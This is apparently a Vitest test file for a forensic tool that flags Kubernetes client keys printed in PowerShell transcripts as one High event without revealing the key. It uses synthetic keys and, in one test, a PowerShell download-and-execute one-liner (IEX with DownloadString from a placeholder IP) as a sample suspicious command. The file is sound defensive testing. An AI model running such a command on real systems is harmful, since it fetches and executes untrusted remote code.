import { describe, it, expect } from "vitest";
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { COLLECTOR_RUN_NOTE } from "../../src/analysis/collectionTimeRows.js";
import { parsePsTranscript } from "../../src/analysis/psTranscriptImport.js";
import { applySeverityFloor } from "../../src/analysis/severityFloor.js";
import type { ForensicEvent } from "../../src/analysis/stateTypes.js";
import { applyToForensicEvent, runTagger } from "../../src/analysis/tagger.js";
import { compileText } from "../../src/analysis/taggerStore.js";
import { fakePemBase64, fakeToken } from "../helpers/printedSecretSamples.js";

// #4176: the client key of a Kubernetes login file is reported wherever it stands in a transcript's
// output, by one High event that never shows it. Real importer and real rules, synthetic data only.

const RULES = compileText(
  readFileSync(fileURLToPath(new URL("../../data/tags.yaml", import.meta.url)), "utf8"),
);
const NAME = "PowerShell_transcript.WS01.AbCdEf12.20990102030405.txt";
const SEP = "**********************";
const NOTE = "A Kubernetes client key printed in this transcript has its own event";
const KEY = fakePemBase64("EC PRIVATE KEY");
const YAML = `    client-key-data: ${KEY}`;
const MANY = Array.from({ length: 2500 }, (_, i) => `printed line ${i}`);

const session = (printed: string[], typed = ["Get-Thing"]): string[] => [
  SEP,
  "Windows PowerShell transcript start",
  "Start time: 20990102030405",
  "Username: EXAMPLE\\alice",
  "Machine: WS01 (Microsoft Windows NT 10.0.19045.0)",
  "Host Application: powershell.exe",
  "Process ID: 4242",
  SEP,
  ...typed.flatMap((command) => [SEP, "Command start time: 20990102031000", SEP, `PS>${command}`]),
  ...printed,
];
const parseFile = (lines: string[], opts = {}) => parsePsTranscript(lines.join("\r\n"), NAME, opts).events;
const parseRows = (lines: string[]) =>
  parsePsTranscript(
    lines
      .map((RawData) =>
        JSON.stringify({
          TimeGenerated: "2099-01-02T03:10:00Z",
          Computer: "ws01.example.test",
          FilePath: `C:\\Transcripts\\${NAME}`,
          RawData,
        }),
      )
      .join("\n"),
    "x.jsonl",
  ).events;

type Row = ReturnType<typeof parseFile>[number];
const isOutput = (e: Row) => e.description.startsWith("PowerShell transcript output");
/** The rows above Info once the tag rules ran, with the tags they got. */
const graded = (events: Row[]) =>
  events
    .map((e, i) => {
      const event = {
        ...e,
        id: `e${i}`,
        relatedFindingIds: [],
        sourceScreenshots: [],
      } as unknown as ForensicEvent;
      const tagged = runTagger([event], RULES).perEvent[0];
      return { event: tagged ? applyToForensicEvent(event, tagged) : event, tags: tagged?.tags ?? [] };
    })
    .filter((r) => r.event.severity !== "Info");

const expectOneHighRow = (events: Row[]) => {
  const rows = graded(events);
  expect(rows.map((r) => [r.event.severity, r.event.mitreTechniques])).toEqual([["High", ["T1552.001"]]]);
  expect(rows[0].event.description).toMatch(/: Kubernetes client key \(value not shown, id [0-9a-f]{6}\)$/);
  expect(rows[0].tags).toEqual(expect.arrayContaining(["kubernetes-key", "credential-access"]));
  expect(JSON.stringify(rows[0].event)).not.toContain(KEY.slice(0, 16));
};

describe("#4176 a Kubernetes client key in transcript output", () => {
  it.each([
    ["YAML", YAML],
    ["JSON", `  "client-key-data": "${KEY}"`],
    ["an equals sign", `client-key-data=${KEY}`],
    ["a PowerShell property list", `client-key-data${" ".repeat(9)}: ${KEY}`],
    ["JSON inside a JSON string", `{"file":"{\\"client-key-data\\":\\"${KEY}\\"}"}`],
  ])("is one High event without the value: %s", (_name, line) => {
    expectOneHighRow(parseFile(session(["users:", line])));
    expectOneHighRow(parseRows(session(["users:", line])));
  });

  it("is reported after the kept output lines, in both input forms", () => {
    for (const events of [parseFile(session([...MANY, YAML])), parseRows(session([...MANY, YAML]))]) {
      expect(events.some((e) => isOutput(e) && e.message?.includes(KEY))).toBe(false);
      expectOneHighRow(events);
    }
  });

  it("is reported at the end of a line that is too long to keep, and when the line is cut inside the key", () => {
    const at = (length: number) =>
      `{"a":"${"word ".repeat(4000).slice(0, length)}","client-key-data":"${KEY}"}`;
    expectOneHighRow(parseFile(session([at(20_000)])));
    expectOneHighRow(parseFile(session([at(11_900)])));
  });

  it("is reported when the event limit leaves no room for output", () => {
    const events = parseFile(session([YAML]), { maxEvents: 2 });
    expect(events.filter((e) => isOutput(e))).toEqual([]);
    expect(events.filter((e) => e.severity === "High")).toHaveLength(1);
  });

  it("is reported when a minimum severity drops the output rows", () => {
    const download = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')";
    const kept = applySeverityFloor(parseFile(session([YAML], [download])), "Medium");
    expect(kept.filter((e) => isOutput(e))).toEqual([]);
    expect(kept.filter((e) => e.description.includes("Kubernetes client key"))).toHaveLength(1);
  });

  it("notes it only on the output row that holds the key, and leaves that row's description alone", () => {
    const long = Array.from({ length: 300 }, (_, i) => `${"word ".repeat(12)}${i}`);
    const events = parseFile(session(["users:", YAML, ...long]));
    expectOneHighRow(events); // the rule still sees the note about 12,000 characters after the key
    const rows = events.filter(isOutput);
    expect(rows.length).toBeGreaterThan(1);
    expect(rows.map((e) => e.severity)).toEqual(rows.map(() => "Info"));
    expect(rows.map((e) => e.message?.includes(`\n${NOTE}\n`))).toEqual(rows.map((_, i) => i === 0));
    expect(rows[0].message).toContain(KEY);
    expect(rows[0].description).toMatch(
      /^PowerShell transcript output \[EXAMPLE\\alice\]: users: \(\+\d+ more/,
    );
    const without = parseFile(
      session([fakeToken(), "client-key-data: REDACTED", fakePemBase64("PRIVATE KEY")]),
    );
    expect(without.some((e) => e.message?.includes(NOTE))).toBe(false);
  });

  it("keeps the collection-tool note last", () => {
    const typed = ["Import-Module Microsoft-Extractor-Suite", "Get-UALAll"];
    const [row] = parseFile(session([YAML], typed)).filter(isOutput);
    expect(row.message).toContain(`\n${NOTE}\n`);
    expect(row.message?.endsWith(`\n${COLLECTOR_RUN_NOTE}`)).toBe(true);
  });
});
